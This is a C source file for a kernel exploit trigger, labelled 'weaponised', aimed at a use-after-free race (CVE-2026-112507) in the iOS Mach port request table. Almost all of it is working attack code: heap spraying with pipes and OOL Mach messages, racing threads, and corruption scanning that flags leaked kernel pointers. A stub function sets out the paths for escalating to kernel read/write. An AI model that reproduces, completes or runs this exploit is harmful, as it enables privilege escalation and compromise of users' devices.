/*
 * Trigger.c — CVE-2026-112507  weaponised trigger
 *
 * Adapts the Cinder27 race harness into an offensive trigger that
 * sprays kalloc_data objects to reclaim freed request-table memory,
 * then detects corruption caused by the stale-index write.
 *
 * Build target: arm64, iPhoneOS SDK, ARC off for this file.
 *   (Mach IPC is C; no ObjC objects are created.)
 *
 * ───────────────────────────────────────────────────────────────
 * STRATEGY
 *
 *   1.  Pre-spray: fill kalloc_data holes with pipe ring buffers
 *       whose contents are a known canary pattern (tag ^ idx).
 *
 *   2.  Grow the per-space request table: allocate N ports, arm
 *       MACH_NOTIFY_SEND_POSSIBLE + MACH_NOTIFY_DEAD_NAME on each.
 *       The table doubles to fit; each doubling is a kalloc_data
 *       realloc — old block freed, new block allocated.
 *
 *   3.  Race: half the threads destroy even-indexed ports (which
 *       can trigger table compaction → old table freed).  The
 *       other half force notification delivery on odd-indexed
 *       ports, which accesses request-table slots through the
 *       stale pointer saved before the concurrent resize.
 *
 *   4.  Mid-race spray: a dedicated thread continuously creates
 *       new pipes of the same size class, hoping one reclaims the
 *       freed table allocation.
 *
 *   5.  Post-race: scan every sprayed pipe for canary corruption.
 *       If a pipe's canary is broken, the stale write landed in it.
 *       Also scan OOL descriptors if that spray was enabled.
 *
 *   6.  Report the offset and value of the corruption.
 *       27write's pipe-hijack chain or our own R/W bootstrap
 *       takes it from there.
 * ───────────────────────────────────────────────────────────────
 */

#include "Trigger.h"
#include "Engine.h"           /* eng_log helpers */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <mach/mach.h>
#include <mach/mach_port.h>
#include <mach/mach_init.h>
#include <mach/message.h>
#include <mach/port.h>
#include <mach/notify.h>
#include <sys/time.h>
#include <errno.h>

/* ── internal log buffer ──────────────────────────────────────── */
static char g_log[8192];
static int  g_log_off;

#define TLOG(fmt, ...) do {                                      \
    int _r = snprintf(g_log + g_log_off,                         \
                      sizeof(g_log) - (size_t)g_log_off,         \
                      fmt "\n", ##__VA_ARGS__);                  \
    if (_r > 0) g_log_off += _r;                                 \
} while (0)

/* ── config copy ──────────────────────────────────────────────── */
static trigger_cfg g_cfg;
static bool        g_inited;

/* ── canary / spray state ─────────────────────────────────────── */
#define CANARY_TAG 0xCA4A6Eu   /* "canary" nibbles */
#define MAX_SPRAY  2048

static int  g_spray_fds[MAX_SPRAY][2];  /* pipe pairs             */
static int  g_spray_count;
static int  g_spray_buf_sz;             /* ring size per pipe      */

/* mid-race spray (second wave) */
static int  g_spray2_fds[MAX_SPRAY][2];
static int  g_spray2_count;

/* OOL descriptor spray */
static mach_port_t g_ool_ports[MAX_SPRAY];
static int         g_ool_count;

/* ── race state ───────────────────────────────────────────────── */
static volatile bool g_race_stop;

typedef struct {
    mach_port_t  *ports;        /* RECEIVE rights       */
    mach_port_t  *notif_ports;  /* previous-notify ports */
    int           depth;        /* ports in this ring    */
    int           tid;
} race_ctx;

/* ── timing helpers ───────────────────────────────────────────── */
static double now_sec(void)
{
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return (double)tv.tv_sec + (double)tv.tv_usec * 1e-6;
}

/* ── canary helpers ───────────────────────────────────────────── */
static void canary_fill(uint8_t *buf, int sz, int idx)
{
    uint32_t *w = (uint32_t *)buf;
    int n = sz / 4;
    for (int i = 0; i < n; i++)
        w[i] = CANARY_TAG ^ (uint32_t)idx ^ (uint32_t)i;
}

static bool canary_check(const uint8_t *buf, int sz, int idx,
                          int *off_out, uint64_t *val_out)
{
    const uint32_t *w = (const uint32_t *)buf;
    int n = sz / 4;
    for (int i = 0; i < n; i++) {
        uint32_t expect = CANARY_TAG ^ (uint32_t)idx ^ (uint32_t)i;
        if (w[i] != expect) {
            if (off_out) *off_out = i * 4;
            if (val_out) {
                /* grab up to 8 bytes at the corruption site */
                uint64_t v = 0;
                int remain = sz - i * 4;
                if (remain > 8) remain = 8;
                memcpy(&v, &w[i], (size_t)remain);
                *val_out = v;
            }
            return true;  /* corrupted */
        }
    }
    return false;  /* clean */
}

/* ── pipe spray ───────────────────────────────────────────────── */
static int spray_pipes(int fds[][2], int *count, int n, int bufsz)
{
    if (n > MAX_SPRAY) n = MAX_SPRAY;
    *count = 0;

    for (int i = 0; i < n; i++) {
        if (pipe(fds[i]) < 0) {
            TLOG("pipe spray: pipe() failed at %d: %s", i, strerror(errno));
            break;
        }
        /* fill the ring buffer to force kernel allocation at bufsz */
        uint8_t *buf = malloc((size_t)bufsz);
        if (!buf) break;
        canary_fill(buf, bufsz, i);
        ssize_t w = write(fds[i][1], buf, (size_t)bufsz);
        free(buf);
        if (w != bufsz) {
            close(fds[i][0]);
            close(fds[i][1]);
            TLOG("pipe spray: short write at %d (%zd/%d)", i, w, bufsz);
            break;
        }
        (*count)++;
    }
    return *count;
}

static void spray_close(int fds[][2], int count)
{
    for (int i = 0; i < count; i++) {
        close(fds[i][0]);
        close(fds[i][1]);
    }
}

/* ── OOL descriptor spray (Mach OOL memory) ───────────────────── */
static int spray_ool(int n)
{
    if (n > MAX_SPRAY) n = MAX_SPRAY;
    g_ool_count = 0;

    mach_port_t task = mach_task_self();

    for (int i = 0; i < n; i++) {
        mach_port_t port;
        kern_return_t kr = mach_port_allocate(task, MACH_PORT_RIGHT_RECEIVE, &port);
        if (kr != KERN_SUCCESS) break;

        /* insert send right so we can message ourselves */
        kr = mach_port_insert_right(task, port, port, MACH_MSG_TYPE_MAKE_SEND);
        if (kr != KERN_SUCCESS) {
            mach_port_deallocate(task, port);
            break;
        }

        /* Send OOL data with canary pattern.
         * The kernel copies this into kalloc_data at our size. */
        uint8_t *ool_data = malloc((size_t)g_spray_buf_sz);
        if (!ool_data) {
            mach_port_deallocate(task, port);
            break;
        }
        canary_fill(ool_data, g_spray_buf_sz, 0x0100 + i);

        struct {
            mach_msg_header_t          hdr;
            mach_msg_body_t            body;
            mach_msg_ool_descriptor_t  ool;
        } msg;
        memset(&msg, 0, sizeof(msg));
        msg.hdr.msgh_bits = MACH_MSGH_BITS_SET(MACH_MSG_TYPE_MAKE_SEND, 0, 0,
                                                 MACH_MSGH_BITS_COMPLEX);
        msg.hdr.msgh_size = sizeof(msg);
        msg.hdr.msgh_remote_port = port;
        msg.hdr.msgh_local_port  = MACH_PORT_NULL;
        msg.body.msgh_descriptor_count = 1;
        msg.ool.address     = ool_data;
        msg.ool.size        = (mach_msg_size_t)g_spray_buf_sz;
        msg.ool.deallocate  = FALSE;
        msg.ool.copy        = MACH_MSG_VIRTUAL_COPY;
        msg.ool.type        = MACH_MSG_OOL_DESCRIPTOR;

        kr = mach_msg(&msg.hdr, MACH_SEND_MSG, sizeof(msg),
                      0, MACH_PORT_NULL,
                      MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
        free(ool_data);
        if (kr != KERN_SUCCESS) {
            mach_port_deallocate(task, port);
            break;
        }
        g_ool_ports[g_ool_count++] = port;
    }
    return g_ool_count;
}

static void ool_cleanup(void)
{
    mach_port_t task = mach_task_self();
    for (int i = 0; i < g_ool_count; i++) {
        /* Receive the message to free the OOL allocation */
        struct {
            mach_msg_header_t          hdr;
            mach_msg_body_t            body;
            mach_msg_ool_descriptor_t  ool;
            mach_msg_trailer_t         trailer;
        } rmsg;
        mach_msg(&rmsg.hdr, MACH_RCV_MSG, 0, sizeof(rmsg),
                 g_ool_ports[i], 0, MACH_PORT_NULL);
        if (rmsg.ool.address) {
            vm_deallocate(task, (vm_address_t)rmsg.ool.address, rmsg.ool.size);
        }
        mach_port_destroy(task, g_ool_ports[i]);
    }
    g_ool_count = 0;
}

/* ── port ring builder (from Cinder27, hardened) ──────────────── */

/*
 * Build a ring of RECEIVE rights with armed notifications.
 * This grows the per-space request table: each armed notification
 * adds an entry, forcing table doublings (kalloc_data reallocs).
 */
static int build_ring(mach_port_t *ports, mach_port_t *notifs, int depth)
{
    mach_port_t task = mach_task_self();
    int armed = 0;

    for (int i = 0; i < depth; i++) {
        kern_return_t kr;
        kr = mach_port_allocate(task, MACH_PORT_RIGHT_RECEIVE, &ports[i]);
        if (kr != KERN_SUCCESS) {
            ports[i] = MACH_PORT_NULL;
            continue;
        }

        /* Insert send right for notification arming */
        kr = mach_port_insert_right(task, ports[i], ports[i],
                                    MACH_MSG_TYPE_MAKE_SEND);
        if (kr != KERN_SUCCESS) {
            mach_port_destroy(task, ports[i]);
            ports[i] = MACH_PORT_NULL;
            continue;
        }

        /* Arm MACH_NOTIFY_SEND_POSSIBLE — this grows the request table */
        mach_port_t prev = MACH_PORT_NULL;
        kr = mach_port_request_notification(
                task, ports[i],
                MACH_NOTIFY_SEND_POSSIBLE, 0,
                ports[i], MACH_MSG_TYPE_MAKE_SEND_ONCE,
                &prev);
        if (kr == KERN_SUCCESS) {
            notifs[i] = prev;
            armed++;
        } else {
            notifs[i] = MACH_PORT_NULL;
        }

        /* Also arm MACH_NOTIFY_DEAD_NAME for more table pressure */
        prev = MACH_PORT_NULL;
        mach_port_request_notification(
                task, ports[i],
                MACH_NOTIFY_DEAD_NAME, 0,
                ports[i], MACH_MSG_TYPE_MAKE_SEND_ONCE,
                &prev);
        /* Ignore result — this is bonus pressure */
    }

    return armed;
}

/* ── race threads ─────────────────────────────────────────────── */

/*
 * Destroyer thread: releases send rights on even-indexed ports.
 * This triggers notification teardown, which may cause the kernel
 * to shrink/realloc the request table, freeing the old one.
 */
static void *destroyer_thread(void *arg)
{
    race_ctx *ctx = (race_ctx *)arg;
    mach_port_t task = mach_task_self();

    while (!g_race_stop) {
        for (int i = 0; i < ctx->depth && !g_race_stop; i += 2) {
            if (ctx->ports[i] == MACH_PORT_NULL) continue;

            /* Check if there's a send right to remove */
            mach_port_urefs_t refs = 0;
            kern_return_t kr = mach_port_get_refs(task, ctx->ports[i],
                                                   MACH_PORT_RIGHT_SEND, &refs);
            if (kr == KERN_SUCCESS && refs > 0) {
                /* Remove one send right — may trigger table compaction */
                mach_port_mod_refs(task, ctx->ports[i],
                                   MACH_PORT_RIGHT_SEND, -1);
            }

            /* Re-insert for next wave */
            if (!g_race_stop) {
                mach_port_insert_right(task, ctx->ports[i], ctx->ports[i],
                                       MACH_MSG_TYPE_MAKE_SEND);
            }
        }
    }
    return NULL;
}

/*
 * Sender thread: fires mach_msg_send on odd-indexed ports.
 * The kernel delivers notifications, which walks the request table
 * using whatever pointer it cached — if the table was freed and
 * reclaimed, this walks into our sprayed data.
 */
static void *sender_thread(void *arg)
{
    race_ctx *ctx = (race_ctx *)arg;

    struct {
        mach_msg_header_t hdr;
        char              pad[64]; /* small inline payload */
    } msg;

    while (!g_race_stop) {
        for (int i = 1; i < ctx->depth && !g_race_stop; i += 2) {
            if (ctx->ports[i] == MACH_PORT_NULL) continue;

            memset(&msg, 0, sizeof(msg));
            msg.hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
            msg.hdr.msgh_size = sizeof(msg);
            msg.hdr.msgh_remote_port = ctx->ports[i];
            msg.hdr.msgh_local_port  = MACH_PORT_NULL;
            msg.hdr.msgh_id          = 0x41414141;

            /* Non-blocking send — we don't care if it succeeds */
            mach_msg(&msg.hdr, MACH_SEND_MSG | MACH_SEND_TIMEOUT,
                     sizeof(msg), 0, MACH_PORT_NULL, 0, MACH_PORT_NULL);
        }
    }
    return NULL;
}

/*
 * Mid-race sprayer: continuously creates pipes to reclaim freed
 * table allocations.  Runs for the duration of the race.
 */
static void *spray_thread(void *arg)
{
    (void)arg;
    int idx = 0;

    while (!g_race_stop && idx < MAX_SPRAY) {
        if (pipe(g_spray2_fds[idx]) < 0) break;

        uint8_t *buf = malloc((size_t)g_spray_buf_sz);
        if (!buf) {
            close(g_spray2_fds[idx][0]);
            close(g_spray2_fds[idx][1]);
            break;
        }
        canary_fill(buf, g_spray_buf_sz, 0x2000 + idx);
        ssize_t w = write(g_spray2_fds[idx][1], buf, (size_t)g_spray_buf_sz);
        free(buf);
        if (w != g_spray_buf_sz) {
            close(g_spray2_fds[idx][0]);
            close(g_spray2_fds[idx][1]);
            break;
        }
        idx++;
        usleep(50);  /* pace to avoid starving race threads */
    }

    g_spray2_count = idx;
    return NULL;
}

/* ── ring teardown (safe) ─────────────────────────────────────── */
static void teardown_ring(mach_port_t *ports, mach_port_t *notifs, int depth)
{
    mach_port_t task = mach_task_self();

    for (int i = 0; i < depth; i++) {
        if (ports[i] == MACH_PORT_NULL) continue;

        /* Check refs before removing to avoid SIGKILL */
        mach_port_urefs_t refs = 0;
        kern_return_t kr = mach_port_get_refs(task, ports[i],
                                               MACH_PORT_RIGHT_SEND, &refs);
        if (kr == KERN_SUCCESS && refs > 0) {
            mach_port_mod_refs(task, ports[i], MACH_PORT_RIGHT_SEND, -1);
        }

        /* Destroy the receive right */
        mach_port_destroy(task, ports[i]);
        ports[i] = MACH_PORT_NULL;
    }
    (void)notifs; /* notifs are send-once rights consumed by destroy */
}

/* ── pipe corruption scanner ──────────────────────────────────── */
static int scan_pipes(int fds[][2], int count, int bufsz,
                       int tag_base, trigger_result *res)
{
    int hits = 0;
    uint8_t *buf = malloc((size_t)bufsz);
    if (!buf) return 0;

    for (int i = 0; i < count; i++) {
        /* non-blocking read peek — data should still be in ring */
        ssize_t r = read(fds[i][0], buf, (size_t)bufsz);
        if (r != bufsz) continue;

        int off = 0;
        uint64_t val = 0;
        if (canary_check(buf, bufsz, tag_base + i, &off, &val)) {
            hits++;
            if (res && res->corruptions == 0) {
                /* record first corruption details */
                res->corrupted_pipe_idx = i;
                res->corrupted_offset   = off;
                res->corrupted_value    = val;
            }
            if (res) res->corruptions++;

            TLOG("CORRUPTION pipe[%d] tag=0x%x off=%d val=0x%llx",
                 i, tag_base + i, off, (unsigned long long)val);

            /* Check if the leaked value looks like a kernel pointer */
            if ((val & 0xFFFFFF0000000000ULL) == 0xFFFFFE0000000000ULL ||
                (val & 0xFFFFFF0000000000ULL) == 0xFFFFFF0000000000ULL) {
                TLOG("  -> looks like kernel pointer: 0x%llx",
                     (unsigned long long)val);
                if (res) {
                    res->leaked_ptr = val;
                    res->result = TRG_LEAK;
                }
            }
        }

        /* Write canary back for the next wave */
        canary_fill(buf, bufsz, tag_base + i);
        write(fds[i][1], buf, (size_t)bufsz);
    }

    free(buf);
    return hits;
}

/* ── public API ───────────────────────────────────────────────── */

void trigger_defaults(trigger_cfg *cfg)
{
    memset(cfg, 0, sizeof(*cfg));
    cfg->workers     = 6;
    cfg->depth       = 64;
    cfg->waves       = 200;
    cfg->spray_pipes = 512;
    cfg->spray_size  = 1024; /* kalloc_data.1024 — match request table */
    cfg->ool_spray_n = 256;
    cfg->seconds     = 15.0f;
    cfg->aggressive  = false;
}

int trigger_init(const trigger_cfg *cfg)
{
    if (g_inited) trigger_cleanup();

    if (cfg) g_cfg = *cfg;
    else     trigger_defaults(&g_cfg);

    g_spray_count  = 0;
    g_spray2_count = 0;
    g_ool_count    = 0;
    g_spray_buf_sz = g_cfg.spray_size;
    g_log_off      = 0;
    g_log[0]       = '\0';

    TLOG("trigger init: workers=%d depth=%d waves=%d spray=%d×%d ool=%d t=%.1fs",
         g_cfg.workers, g_cfg.depth, g_cfg.waves,
         g_cfg.spray_pipes, g_cfg.spray_size,
         g_cfg.ool_spray_n, g_cfg.seconds);

    g_inited = true;
    return 0;
}

int trigger_fire(trigger_result *res)
{
    if (!g_inited) return TRG_NONE;

    memset(res, 0, sizeof(*res));
    double t0 = now_sec();

    /* Phase 1: Pre-spray pipes to fill kalloc_data holes */
    TLOG("phase 1: pre-spray %d pipes × %d bytes", g_cfg.spray_pipes, g_spray_buf_sz);
    spray_pipes(g_spray_fds, &g_spray_count, g_cfg.spray_pipes, g_spray_buf_sz);
    TLOG("  sprayed %d pipes", g_spray_count);

    /* Phase 1b: OOL spray for a second chance at reclamation */
    if (g_cfg.ool_spray_n > 0) {
        TLOG("phase 1b: OOL spray %d × %d bytes", g_cfg.ool_spray_n, g_spray_buf_sz);
        spray_ool(g_cfg.ool_spray_n);
        TLOG("  sprayed %d OOL descriptors", g_ool_count);
    }

    /* Phase 2-5: Race loop */
    int best_result = TRG_NONE;

    for (int wave = 0; wave < g_cfg.waves; wave++) {
        if (now_sec() - t0 > (double)g_cfg.seconds) {
            TLOG("deadline reached at wave %d", wave);
            res->result = TRG_TIMEOUT;
            break;
        }

        /* Phase 2: Build port ring → grows request table */
        mach_port_t *ports  = calloc((size_t)g_cfg.depth, sizeof(mach_port_t));
        mach_port_t *notifs = calloc((size_t)g_cfg.depth, sizeof(mach_port_t));
        if (!ports || !notifs) {
            free(ports); free(notifs);
            break;
        }

        int armed = build_ring(ports, notifs, g_cfg.depth);
        if (armed < g_cfg.depth / 2) {
            TLOG("wave %d: only armed %d/%d, skipping", wave, armed, g_cfg.depth);
            teardown_ring(ports, notifs, g_cfg.depth);
            free(ports); free(notifs);
            continue;
        }

        /* Phase 3: Start race threads + mid-race sprayer */
        g_race_stop   = false;
        g_spray2_count = 0;

        int n_threads = g_cfg.workers + 1; /* +1 for sprayer */
        pthread_t *threads = calloc((size_t)n_threads, sizeof(pthread_t));
        race_ctx  *ctxs    = calloc((size_t)g_cfg.workers, sizeof(race_ctx));

        for (int t = 0; t < g_cfg.workers; t++) {
            ctxs[t].ports  = ports;
            ctxs[t].notif_ports = notifs;
            ctxs[t].depth  = g_cfg.depth;
            ctxs[t].tid    = t;

            if (t % 2 == 0)
                pthread_create(&threads[t], NULL, destroyer_thread, &ctxs[t]);
            else
                pthread_create(&threads[t], NULL, sender_thread, &ctxs[t]);
        }
        pthread_create(&threads[g_cfg.workers], NULL, spray_thread, NULL);

        /* Let the race run — tuned duration per wave */
        usleep(50000); /* 50ms per wave */

        /* Phase 4: Stop race */
        g_race_stop = true;
        for (int t = 0; t < n_threads; t++)
            pthread_join(threads[t], NULL);
        free(threads);
        free(ctxs);

        /* Phase 5: Scan for corruption */
        int hits = scan_pipes(g_spray_fds, g_spray_count, g_spray_buf_sz, 0, res);

        /* Also scan mid-race spray pipes */
        hits += scan_pipes(g_spray2_fds, g_spray2_count, g_spray_buf_sz, 0x2000, res);

        /* Clean up mid-race spray */
        spray_close(g_spray2_fds, g_spray2_count);
        g_spray2_count = 0;

        /* Teardown ring for this wave */
        teardown_ring(ports, notifs, g_cfg.depth);
        free(ports);
        free(notifs);

        res->waves_done = wave + 1;

        if (hits > 0) {
            TLOG("wave %d: %d corruption(s) detected!", wave, hits);
            if (res->result == 0) res->result = TRG_PIPE_HIT;
            best_result = res->result;
            break;  /* success — stop racing */
        }

        /* Progress tick every 10 waves */
        if (wave > 0 && wave % 10 == 0) {
            TLOG("wave %d/%d (%.1fs) — no hit yet",
                 wave, g_cfg.waves, now_sec() - t0);
        }
    }

    /* Clean up pre-spray */
    spray_close(g_spray_fds, g_spray_count);
    g_spray_count = 0;

    if (g_cfg.ool_spray_n > 0) ool_cleanup();

    double elapsed = now_sec() - t0;
    TLOG("trigger_fire done: result=%d waves=%d corruptions=%d %.1fs",
         res->result, res->waves_done, res->corruptions, elapsed);

    /* Copy log to result */
    memcpy(res->log, g_log, sizeof(res->log));

    if (best_result > res->result) res->result = best_result;
    return res->result;
}

int trigger_establish_krw(
        bool (**kread)(uint64_t, void*, size_t),
        bool (**kwrite)(uint64_t, const void*, size_t))
{
    /*
     * Full R/W bootstrap from corruption.
     * This is a stub for now — the first on-device run will tell us
     * WHAT gets corrupted and HOW (zero path, mark path, query path),
     * and we'll build the R/W escalation from that specific corruption
     * pattern.
     *
     * The escalation strategy depends on the corruption:
     *
     *   Zero path (16 bytes zeroed):
     *     If we can zero a pipe's internal buffer pointer → pipe
     *     reads from address 0 → not directly useful but can be
     *     chained with a remap to map kernel memory at address 0.
     *
     *   Mark path (flag bits set via RMW):
     *     If we can set bits in a pipe's size field → the pipe
     *     thinks its ring buffer is larger than it is → OOB read
     *     off the end of the allocation → info leak.
     *
     *   Query path (read from reclaimed memory):
     *     Kernel reads OUR data as a request-table entry → the
     *     fields we control become a port name and notification
     *     type → type confusion if we craft the values.
     *
     * For now, trigger_fire() reports the corruption details.
     * We iterate on-device to determine the right path.
     */
    (void)kread;
    (void)kwrite;
    TLOG("trigger_establish_krw: not yet implemented — run trigger_fire first");
    return TRG_NONE;
}

void trigger_cleanup(void)
{
    if (!g_inited) return;

    spray_close(g_spray_fds, g_spray_count);
    g_spray_count = 0;

    spray_close(g_spray2_fds, g_spray2_count);
    g_spray2_count = 0;

    ool_cleanup();

    g_inited = false;
    TLOG("trigger cleanup done");
}

const char *trigger_last_log(void)
{
    return g_log;
}
